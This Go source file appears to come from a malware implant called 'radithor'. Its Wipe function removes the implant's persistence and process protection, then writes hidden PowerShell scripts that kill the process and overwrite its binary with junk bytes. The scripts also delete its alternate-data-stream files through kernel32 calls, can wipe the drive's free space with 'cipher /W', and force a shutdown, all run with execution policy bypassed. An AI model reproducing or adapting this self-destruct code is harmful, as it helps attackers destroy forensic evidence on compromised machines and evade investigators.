package core_funcs

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"

	"radithor/core"
	"radithor/core/persistence"
	"radithor/funcs"
	"radithor/store"

	"github.com/horobimasu/gotils"
)

var cipherDriveScript = "" +
	"cipher /W:%s:\n" + // the drive where rad is in
	"shutdown /s /f /t 4\n" +
	"[System.IO.File]::Delete(%q)" // the path of this script

var wipeScript = "" +
	"sleep 1\n" +
	"$j=%q\n" + // the path of rad
	"kill -fo -id %d\n" + // the pid of rad
	"attrib -h -s $j\n" +
	"[System.IO.File]::WriteAllBytes($j,[byte[]](0x00)*(Get-Item $j).Length)\n" +
	"[System.IO.File]::WriteAllBytes($j,[byte[]](0xFF)*(Get-Item $j).Length)\n" +
	"%s\n" + // start <cipher drive script path> if it exists
	"[System.IO.File]::Delete($j)\n" +
	"%s" + // $k::DeleteFileW on any disk files (this wont be populated, its just so i can keep the string on 1 line)
	"[System.IO.File]::Delete(%q)" // the path of this script

// all because powershell 5.1 cant do things to adss directly
var wipeAdsScript = "" +
	"$k = Add-Type -name n -pas -mem @'\n" +
	"[DllImport(\"kernel32\",CharSet=CharSet.Unicode)]\n" +
	"public static extern bool DeleteFileW(string a);\n" +
	"[DllImport(\"kernel32\",CharSet=CharSet.Unicode)]\n" +
	"public static extern Microsoft.Win32.SafeHandles.SafeFileHandle CreateFileW(string a,uint b,uint c,IntPtr d,uint e,uint f,IntPtr g);\n" +
	"[DllImport(\"kernel32\")]\n" +
	"public static extern bool WriteFile(Microsoft.Win32.SafeHandles.SafeFileHandle a,byte[] b,uint c,out uint d,IntPtr e);\n" +
	"[DllImport(\"kernel32\")]\n" +
	"public static extern uint SetFilePointer(Microsoft.Win32.SafeHandles.SafeFileHandle a,int b,IntPtr c,uint d);\n" +
	"'@\n" +
	"sleep 1\n" +
	"$j='%s'\n" + // the path of rad
	"kill -fo -id %d\n" + // the pid of rad
	"$p=$k::CreateFileW($j,0x40000000,0,0,3,0,0)\n" +
	"$u=[byte[]]::new((Get-Item $j).Length)\n" +
	"$v=[byte[]]::new((Get-Item $j).Length)\n" +
	"for($i=0;$i -lt $v.Length;$i++){$v[$i]=0xFF}\n" +
	"try{\n" +
	"$k::WriteFile($p,$u,$u.Length,[ref]$null,0)\n" +
	"$k::SetFilePointer($p,0,[IntPtr]::Zero,0)\n" +
	"$k::WriteFile($p,$v,$v.Length,[ref]$null,0)\n" +
	"}\n" +
	"finally{$p.Dispose()}\n" +
	"%s\n" + // start <cipher drive script path> if it exists
	"%s" + // $k::DeleteFileW on any disk files
	"$k::DeleteFileW($j)\n" +
	"$k::DeleteFileW('%s')" // the path of this script

func Wipe(cipherDrive bool) error {
	core.LogInfo("[Wipe] reached!")

	funcs.DenyTerminate(false)
	funcs.SetCritical(false)
	persistence.Unpersist()

	var cipherPath, cipherLine string // the line of the wipe script that starts the cipher script

	if cipherDrive {
		cipherName := fmt.Sprintf("%s.ps1", gotils.GenRandomString(6, gotils.CHARSET_ALPHABETIC))
		cipherPath = filepath.Join(os.TempDir(), cipherName)

		cipherDriveScript = fmt.Sprintf(cipherDriveScript, filepath.VolumeName(store.ExecPath), cipherPath)

		err := os.WriteFile(cipherPath, []byte(cipherDriveScript), 0666)
		if err != nil {
			return err
		}

		cipherLine = fmt.Sprintf("start %s", cipherPath)
	}

	wipeName := fmt.Sprintf("%s.ps1", gotils.GenRandomString(6, gotils.CHARSET_ALPHABETIC))
	wipePath := filepath.Join(os.TempDir(), wipeName)

	var deleteDiskFiles strings.Builder

	if store.IsAds {
		wipeScript = wipeAdsScript

		files, err := core.GetAllDiskFiles("")
		if err == nil {
			for _, file := range files {
				fmt.Fprintf(&deleteDiskFiles, "$k::DeleteFileW('%s')\n", file.Path) // remember to match $k with wipeAdsScript
			}
		} else {
			core.LogWarning("[Wipe] failed to get disk files - %v", err)
		}
	}

	if store.DEBUG_MODE_ENABLED && !store.IsAds {
		files, err := core.GetAllDiskFiles("")
		if err == nil {
			for _, file := range files {
				os.Remove(file.Path)
			}
		} else {
			core.LogWarning("[Wipe] failed to get disk files - %v", err)
		}
	}

	wipeScript = fmt.Sprintf(wipeScript, store.ExecPath, os.Getpid(), cipherLine, deleteDiskFiles.String(), wipePath)

	err := os.WriteFile(wipePath, []byte(wipeScript), 0666)
	if err != nil {
		return err
	}

	core.RemoveMutex()

	defer os.Exit(0)

	return gotils.RunProgram("powershell", "-nop", "-w", "hidden", "-ep", "bypass", "-file", wipePath)
}
